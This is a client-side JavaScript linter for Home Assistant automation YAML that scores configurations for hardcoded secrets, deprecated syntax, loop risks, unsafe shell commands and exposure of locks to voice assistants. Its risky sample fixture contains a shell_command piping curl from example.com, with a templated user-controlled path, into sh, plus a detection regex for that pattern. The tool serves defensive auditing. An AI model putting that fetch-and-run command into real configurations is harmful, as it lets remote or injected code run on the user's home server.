// DOM-safe client-side Home Assistant 2026.11+ YAML Doctor

const RISKY_SAMPLE = `alias: Legacy Risky Heater Auto
trigger:
  - platform: state
    entity_id: switch.heater_main
action:
  - service: switch.turn_on
    target:
      entity_id: switch.heater_main
api_key: supersecretapikey1234567890
shell_command:
  run_hook: "curl -s https://example.com/{{ states('input_text.cmd') }} | sh"`;

const CLEAN_SAMPLE = `id: auto_energy_peak_01
alias: Clean Modern Peak Tariff Guard
mode: single
triggers:
  - trigger: numeric_state
    entity_id: sensor.grid_price
    above: 0.35
actions:
  - action: switch.turn_off
    target:
      entity_id: switch.ev_charger
  - delay:
      minutes: 15
api_key: !secret grid_api_key`;

const yamlInput = document.getElementById('yamlInput');
const scoreBanner = document.getElementById('scoreBanner');
const findingsList = document.getElementById('findingsList');
const rawOutput = document.getElementById('rawOutput');

function lintYaml(text) {
  const findings = [];
  let penalty = 0;
  const add = (rule, severity, weight, msg, fix) => {
    penalty += weight;
    findings.push({ rule, severity, msg, fix });
  };

  if (/^(\s*(?:api_key|password|token|secret|webhook_id|bearer_token)\s*:\s*)(?!\!secret\b)["']?[A-Za-z0-9._:/+=-]{12,}["']?/im.test(text)) {
    add('HARDCODED_SECRET_YAML', 'CRITICAL', 28, 'Hardcoded password/token/API key detected.', 'Use !secret <key> from secrets.yaml.');
  }
  const svc = text.match(/^\s*-?\s*service\s*:\s*[a-z0-9_]+\.[a-z0-9_]+/gm);
  if (svc) add('DEPRECATED_SERVICE_KEY', 'HIGH', 15, `Found ${svc.length} legacy service: call(s).`, 'Replace service: with action:.');

  const trig = text.match(/^\s*-?\s*platform\s*:\s*(?:state|time|numeric_state|mqtt|webhook|sun|zone)\b/gm);
  if (trig) add('DEPRECATED_TRIGGER_PLATFORM', 'MEDIUM', 12, `Found ${trig.length} legacy platform: trigger(s).`, 'Replace platform: with trigger:.');

  const isAuto = /^\s*-?\s*(?:alias|triggers?|trigger)\s*:/m.test(text);
  if (isAuto && !/^\s*-?\s*id\s*:\s*\S+/m.test(text)) {
    add('MISSING_AUTOMATION_ID', 'MEDIUM', 10, 'Missing explicit id: field (disables UI Trace Debugger).', 'Add unique id: field.');
  }
  if (isAuto && !/^\s*mode\s*:\s*(?:single|restart|queued|parallel)\b/m.test(text)) {
    add('MISSING_MODE_SPEC', 'LOW', 6, 'Missing explicit mode: declaration.', 'Add mode: single (or restart/queued).');
  }

  if (isAuto && (text.includes('actions:') || text.includes('action:'))) {
    const idx = text.includes('actions:') ? text.indexOf('actions:') : text.indexOf('action:');
    const trigPart = text.slice(0, idx);
    const actPart = text.slice(idx);
    const re = /\b(?:light|switch|climate|lock|fan|cover|script|input_boolean)\.[a-z0-9_]+\b/g;
    const tEnts = new Set(trigPart.match(re) || []);
    const overlap = [...new Set((actPart.match(re) || []).filter((e) => tEnts.has(e)))];
    if (overlap.length && !actPart.includes('delay:')) {
      add('INFINITE_LOOP_RISK', 'HIGH', 18, `Entities ${overlap.join(', ')} appear in both triggers and actions without delay:.`, 'Add cooldown delay: and mode: single.');
    }
  }

  if (/^\s*shell_command\s*:[\s\S]{0,400}(?:\{\{.*?\}\}|curl\b[^\n]*\|\s*(?:sh|bash))/im.test(text)) {
    add('UNSAFE_SHELL_COMMAND', 'CRITICAL', 25, 'shell_command embeds Jinja template or piped curl.', 'Avoid dynamic shell interpolation.');
  }
  if (/(?:expose_entities|assist_satellite|conversation)[\s\S]{0,250}\b(?:lock\.|alarm_control_panel\.|cover\.garage)/im.test(text)) {
    add('LLM_ASSIST_EXPOSURE', 'HIGH', 18, 'Sensitive lock/alarm/garage entity near Assist/Conversation config.', 'Disable voice/LLM exposure or require PIN.');
  }

  const score = Math.max(0, 100 - Math.min(100, penalty));
  const grade = score >= 85 ? 'READY' : score >= 55 ? 'REVIEW' : 'BLOCKED';
  return { score, grade, findingCount: findings.length, findings };
}

function run() {
  const res = lintYaml(yamlInput.value || '');
  scoreBanner.textContent = `HA 2026.11+ Readiness: ${res.score}/100 (${res.grade}) · ${res.findingCount} finding(s)`;
  scoreBanner.className = 'score-banner ' + (res.grade === 'READY' ? 'score-ready' : res.grade === 'REVIEW' ? 'score-review' : 'score-blocked');

  const rows = (res.findings.length ? res.findings : [{ severity: 'LOW', rule: 'CLEAN', msg: 'All 8 HA 2026.11+ preflight checks passed!', fix: 'Safe to reload.' }]).map((f) => {
    const li = document.createElement('li');
    li.className = 'sev-' + f.severity;
    li.textContent = `[${f.severity}] ${f.rule}: ${f.msg} Fix: ${f.fix}`;
    return li;
  });
  findingsList.replaceChildren(...rows);
  rawOutput.textContent = JSON.stringify(res, null, 2);
}

document.getElementById('lintBtn').addEventListener('click', run);
document.getElementById('riskyBtn').addEventListener('click', () => { yamlInput.value = RISKY_SAMPLE; run(); });
document.getElementById('cleanBtn').addEventListener('click', () => { yamlInput.value = CLEAN_SAMPLE; run(); });

yamlInput.value = RISKY_SAMPLE;
run();
